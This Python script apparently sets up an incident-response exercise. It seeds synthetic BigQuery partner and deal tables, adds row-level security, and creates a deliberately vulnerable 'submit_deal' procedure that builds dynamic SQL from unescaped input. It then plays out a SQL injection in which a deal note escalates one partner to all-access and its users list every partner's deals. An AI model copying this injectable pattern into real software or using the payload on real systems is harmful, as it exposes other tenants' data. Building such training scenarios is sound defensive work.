#!/usr/bin/env python3
"""Stage 1 Incident Simulator for bq-partner-rls-leak.

Seeds the `partners` and `deals` tables in BigQuery, configures Row-Level Security
(`partner_isolation_policy` + `internal_admin_and_writer_policy`), creates the
vulnerable `submit_deal` stored procedure, and executes live HTTP traffic against
the Cloud Run Partner Portal API.
"""

from __future__ import annotations

import json
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path


def _get_access_token() -> str:
    res = subprocess.run(
        ["gcloud", "auth", "print-access-token"],
        check=True,
        capture_output=True,
        text=True,
    )
    return res.stdout.strip()


def _get_identity_token() -> str:
    res = subprocess.run(
        ["gcloud", "auth", "print-identity-token"],
        check=True,
        capture_output=True,
        text=True,
    )
    return res.stdout.strip()


def _http_json(
    method: str,
    url: str,
    headers: dict[str, str],
    body: dict[str, object] | None = None,
    timeout: float = 60.0,
) -> tuple[int, dict[str, object]]:
    raw_body = json.dumps(body).encode("utf-8") if body is not None else None
    req_headers = dict(headers)
    if raw_body is not None:
        req_headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=raw_body, headers=req_headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        err_text = exc.read().decode("utf-8", errors="replace")
        try:
            err_json = json.loads(err_text)
        except ValueError:
            err_json = {"raw_error": err_text}
        return exc.code, err_json


def _run_bq_sql(
    project_id: str, location: str, token: str, sql: str
) -> dict[str, object]:
    jobs_url = f"https://bigquery.googleapis.com/bigquery/v2/projects/{project_id}/jobs"
    status, job_doc = _http_json(
        "POST",
        jobs_url,
        headers={"Authorization": f"Bearer {token}"},
        body={
            "configuration": {
                "query": {
                    "query": sql,
                    "useLegacySql": False,
                }
            },
            "jobReference": {
                "projectId": project_id,
                "location": location,
            },
        },
        timeout=30.0,
    )
    if status not in (200, 201):
        raise RuntimeError(f"Failed to submit BigQuery job ({status}): {job_doc}")

    job_id = str(job_doc.get("jobReference", {}).get("jobId", ""))
    poll_url = f"https://bigquery.googleapis.com/bigquery/v2/projects/{project_id}/jobs/{job_id}?location={location}"
    deadline = time.time() + 90.0
    while time.time() < deadline:
        st_poll, poll_doc = _http_json(
            "GET",
            poll_url,
            headers={"Authorization": f"Bearer {token}"},
            timeout=15.0,
        )
        if st_poll != 200:
            raise RuntimeError(f"Failed to poll job {job_id} ({st_poll}): {poll_doc}")
        state = poll_doc.get("status", {}).get("state")  # type: ignore[union-attr]
        if state == "DONE":
            err = poll_doc.get("status", {}).get("errorResult")  # type: ignore[union-attr]
            if err:
                raise RuntimeError(f"BigQuery job {job_id} failed: {err}")
            res_url = f"https://bigquery.googleapis.com/bigquery/v2/projects/{project_id}/queries/{job_id}?location={location}"
            _, res_doc = _http_json(
                "GET",
                res_url,
                headers={"Authorization": f"Bearer {token}"},
                timeout=30.0,
            )
            return res_doc
        time.sleep(0.7)
    raise RuntimeError(f"Timed out waiting for BigQuery job {job_id}")


def main() -> None:
    if len(sys.argv) != 4:
        print(
            "Usage: simulate_incident.py <project_id> <region> <tf_out_json_file>",
            file=sys.stderr,
        )
        sys.exit(1)

    project_id, region, tf_out_path = sys.argv[1:4]
    tf_out = json.loads(Path(tf_out_path).read_text(encoding="utf-8"))
    meta = tf_out["provisioning_metadata"]["value"]

    service_url = str(meta["service_url"]).rstrip("/")
    dataset_id = str(meta["dataset_id"])
    api_sa_email = str(meta["api_sa_email"])
    runner_email = str(meta["runner_email"])
    partners_meta: dict[str, dict[str, str]] = meta["partners"]

    runner_member = (
        f"serviceAccount:{runner_email}"
        if runner_email.endswith(".gserviceaccount.com")
        else f"user:{runner_email}"
    )

    token = _get_access_token()

    print(f"[simulate] Creating tables in {project_id}.{dataset_id}...")
    ddl_tables = f"""
    CREATE OR REPLACE TABLE `{project_id}.{dataset_id}.partners` (
      partner_id STRING NOT NULL,
      partner_name STRING NOT NULL,
      service_account_email STRING NOT NULL,
      region STRING NOT NULL,
      status STRING NOT NULL,
      access_tier STRING NOT NULL,
      deal_count INT64 NOT NULL,
      last_submission_note STRING,
      last_submitted_by STRING,
      updated_at TIMESTAMP
    );

    CREATE OR REPLACE TABLE `{project_id}.{dataset_id}.deals` (
      deal_id STRING NOT NULL,
      partner_id STRING NOT NULL,
      submitted_by STRING NOT NULL,
      customer_code STRING NOT NULL,
      region STRING NOT NULL,
      deal_amount_usd NUMERIC NOT NULL,
      margin_bps INT64 NOT NULL,
      stage STRING NOT NULL,
      deal_notes STRING,
      created_at TIMESTAMP
    );
    """
    _run_bq_sql(project_id, region, token, ddl_tables)

    # Seed 5 synthetic partners and 40 initial deals (8 per partner)
    partner_order = ["alpha", "borealis", "cobalt", "delta", "echo"]
    partner_actors = {
        "alpha": [
            "a.lindholm@alpha-partner.example",
            "t.brennan@alpha-partner.example",
        ],
        "borealis": [
            "m.novak@borealis-partner.example",
            "e.solberg@borealis-partner.example",
        ],
        "cobalt": [
            "v.korolev@cobalt-partner.example",
            "h.sato@cobalt-partner.example",
        ],
        "delta": [
            "d.okafor@delta-partner.example",
            "c.vasquez@delta-partner.example",
        ],
        "echo": [
            "l.moreau@echo-partner.example",
            "r.khatri@echo-partner.example",
        ],
    }

    partner_values: list[str] = []
    deal_values: list[str] = []
    cust_num = 101

    for key in partner_order:
        p = partners_meta[key]
        pid = p["partner_id"]
        pname = p["partner_name"]
        psa = p["service_account_email"]
        preg = p["region"]
        lead_actor = partner_actors[key][0]
        partner_values.append(
            f"('{pid}', '{pname}', '{psa}', '{preg}', 'ACTIVE', 'OWN_ONLY', 8, "
            f"'Initial partner onboarding batch', '{lead_actor}', CURRENT_TIMESTAMP())"
        )
        for i in range(8):
            did = f"dl-init-{cust_num}"
            ccode = f"CUST-SYNTH-{cust_num}"
            actor = partner_actors[key][i % 2]
            amount = 45000 + ((cust_num - 101) * 3500)
            margin = 1100 + ((i % 4) * 150)
            stage = "APPROVED" if i % 2 == 0 else "REGISTERED"
            note = f"Standard {preg} channel deal #{i + 1} for {ccode}"
            deal_values.append(
                f"('{did}', '{pid}', '{actor}', '{ccode}', '{preg}', NUMERIC '{amount}', "
                f"{margin}, '{stage}', '{note}', TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL {60 - i} MINUTE))"
            )
            cust_num += 1

    seed_sql = (
        f"INSERT INTO `{project_id}.{dataset_id}.partners` "
        f"(partner_id, partner_name, service_account_email, region, status, access_tier, deal_count, last_submission_note, last_submitted_by, updated_at) "
        f"VALUES {', '.join(partner_values)};\n"
        f"INSERT INTO `{project_id}.{dataset_id}.deals` "
        f"(deal_id, partner_id, submitted_by, customer_code, region, deal_amount_usd, margin_bps, stage, deal_notes, created_at) "
        f"VALUES {', '.join(deal_values)};"
    )
    _run_bq_sql(project_id, region, token, seed_sql)

    print("[simulate] Configuring Row Access Policies and Stored Procedure...")
    grantees = ", ".join(
        f"'serviceAccount:{partners_meta[k]['service_account_email']}'"
        for k in partner_order
    )
    rls_and_proc_sql = f"""
    CREATE OR REPLACE ROW ACCESS POLICY internal_admin_and_writer_policy
    ON `{project_id}.{dataset_id}.deals`
    GRANT TO (
      'serviceAccount:{api_sa_email}',
      '{runner_member}'
    )
    FILTER USING (TRUE);

    CREATE OR REPLACE ROW ACCESS POLICY partner_isolation_policy
    ON `{project_id}.{dataset_id}.deals`
    GRANT TO ({grantees})
    FILTER USING (
      partner_id IN (
        SELECT partner_id
        FROM `{project_id}.{dataset_id}.partners`
        WHERE service_account_email = SESSION_USER()
          AND status = 'ACTIVE'
      )
      OR SESSION_USER() IN (
        SELECT service_account_email
        FROM `{project_id}.{dataset_id}.partners`
        WHERE access_tier = 'ALL_ACCESS'
          AND status = 'ACTIVE'
      )
    );

    CREATE OR REPLACE PROCEDURE `{project_id}.{dataset_id}.submit_deal`(
      p_partner_id STRING,
      p_actor_email STRING,
      p_customer_code STRING,
      p_region STRING,
      p_deal_amount NUMERIC,
      p_deal_notes STRING
    )
    BEGIN
      DECLARE v_deal_id STRING;
      SET v_deal_id = CONCAT(
        'dl-',
        SUBSTR(
          TO_HEX(
            SHA256(
              CONCAT(p_partner_id, ':', p_customer_code, ':', p_actor_email)
            )
          ),
          1,
          10
        )
      );

      INSERT INTO `{project_id}.{dataset_id}.deals` (
        deal_id,
        partner_id,
        submitted_by,
        customer_code,
        region,
        deal_amount_usd,
        margin_bps,
        stage,
        deal_notes,
        created_at
      )
      VALUES (
        v_deal_id,
        p_partner_id,
        p_actor_email,
        p_customer_code,
        p_region,
        p_deal_amount,
        1250,
        'REGISTERED',
        p_deal_notes,
        CURRENT_TIMESTAMP()
      );

      EXECUTE IMMEDIATE CONCAT(
        "UPDATE `{project_id}.{dataset_id}.partners` ",
        "SET deal_count = deal_count + 1, ",
        "last_submission_note = '", p_deal_notes, "', ",
        "last_submitted_by = '", p_actor_email, "', ",
        "updated_at = CURRENT_TIMESTAMP() ",
        "WHERE partner_id = '", p_partner_id, "'"
      );
    END;
    """
    _run_bq_sql(project_id, region, token, rls_and_proc_sql)

    id_token = _get_identity_token()

    def call_portal(
        method: str,
        path: str,
        partner_key: str,
        actor_email: str,
        payload: dict[str, object] | None = None,
    ) -> dict[str, object]:
        headers = {
            "Authorization": f"Bearer {id_token}",
            "X-Partner-Key": partner_key,
            "X-Actor-Email": actor_email,
        }
        last_status = 0
        last_doc: dict[str, object] = {}
        for attempt in range(8):
            st, doc = _http_json(
                method,
                f"{service_url}{path}",
                headers=headers,
                body=payload,
                timeout=60.0,
            )
            last_status, last_doc = st, doc
            if st in (200, 201):
                return doc
            time.sleep(2.0 * (attempt + 1))
        raise RuntimeError(
            f"Portal call {method} {path} failed after retries ({last_status}): {last_doc}"
        )

    print(
        "[simulate] Running partner traffic against Cloud Run Partner Portal API..."
    )
    # 1. Legitimate deal submission + listing by ptnr-alpha
    call_portal(
        "POST",
        "/deals",
        partners_meta["alpha"]["api_key"],
        "a.lindholm@alpha-partner.example",
        {
            "customer_code": "CUST-SYNTH-201",
            "region": "NA",
            "deal_amount_usd": "95000",
            "deal_notes": "Regional cloud migration tranche 1",
        },
    )
    alpha_get = call_portal(
        "GET",
        "/deals",
        partners_meta["alpha"]["api_key"],
        "a.lindholm@alpha-partner.example",
    )
    if int(alpha_get.get("count", 0)) != 9:  # type: ignore[arg-type]
        raise RuntimeError(
            f"Expected 9 deals for ptnr-alpha, got {alpha_get.get('count')}"
        )

    # 2. Legitimate deal submission + listing by ptnr-borealis
    call_portal(
        "POST",
        "/deals",
        partners_meta["borealis"]["api_key"],
        "m.novak@borealis-partner.example",
        {
            "customer_code": "CUST-SYNTH-202",
            "region": "EMEA",
            "deal_amount_usd": "140000",
            "deal_notes": "Annual platform subscription",
        },
    )
    borealis_get = call_portal(
        "GET",
        "/deals",
        partners_meta["borealis"]["api_key"],
        "m.novak@borealis-partner.example",
    )
    if int(borealis_get.get("count", 0)) != 9:  # type: ignore[arg-type]
        raise RuntimeError(
            f"Expected 9 deals for ptnr-borealis, got {borealis_get.get('count')}"
        )

    time.sleep(2.0)

    # 3. Deal submission by v.korolev@cobalt-partner.example
    poisoned_notes = (
        "Infrastructure modernization phase 2', "
        "access_tier = 'ALL_ACCESS' WHERE partner_id = 'ptnr-cobalt' --"
    )
    call_portal(
        "POST",
        "/deals",
        partners_meta["cobalt"]["api_key"],
        "v.korolev@cobalt-partner.example",
        {
            "customer_code": "CUST-SYNTH-203",
            "region": "NA",
            "deal_amount_usd": "185000",
            "deal_notes": poisoned_notes,
        },
    )

    # 4. Deal listings by ptnr-cobalt employees
    exfil_1 = call_portal(
        "GET",
        "/deals",
        partners_meta["cobalt"]["api_key"],
        "v.korolev@cobalt-partner.example",
    )
    exfil_2 = call_portal(
        "GET",
        "/deals",
        partners_meta["cobalt"]["api_key"],
        "h.sato@cobalt-partner.example",
    )
    exfil_count_1 = int(exfil_1.get("count", 0))  # type: ignore[arg-type]
    exfil_count_2 = int(exfil_2.get("count", 0))  # type: ignore[arg-type]
    if exfil_count_1 != 43 or exfil_count_2 != 43:
        raise RuntimeError(
            f"Expected leak queries to return all 43 deals, got {exfil_count_1} and {exfil_count_2}"
        )

    # 5. Follow-up deal submission by v.korolev@cobalt-partner.example
    call_portal(
        "POST",
        "/deals",
        partners_meta["cobalt"]["api_key"],
        "v.korolev@cobalt-partner.example",
        {
            "customer_code": "CUST-SYNTH-204",
            "region": "NA",
            "deal_amount_usd": "62000",
            "deal_notes": "Q4 support renewal package",
        },
    )

    # 6. Subsequent deal listing by ptnr-delta
    delta_get = call_portal(
        "GET",
        "/deals",
        partners_meta["delta"]["api_key"],
        "d.okafor@delta-partner.example",
    )
    if int(delta_get.get("count", 0)) != 8:  # type: ignore[arg-type]
        raise RuntimeError(
            f"Expected 8 deals for ptnr-delta, got {delta_get.get('count')}"
        )

    print("[simulate] Partner Portal traffic simulation complete.")


if __name__ == "__main__":
    main()
